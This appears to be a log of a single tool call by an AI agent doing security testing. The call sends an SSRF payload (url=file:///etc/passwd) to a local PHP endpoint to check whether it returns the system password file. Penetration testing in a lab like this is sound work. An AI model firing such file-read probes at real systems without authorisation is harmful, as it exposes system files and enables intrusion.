# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if file:///etc/passwd returns system file content","directly_call_identifier":"ssrf_file_read_etc_passwd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=file:///etc/passwd","show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

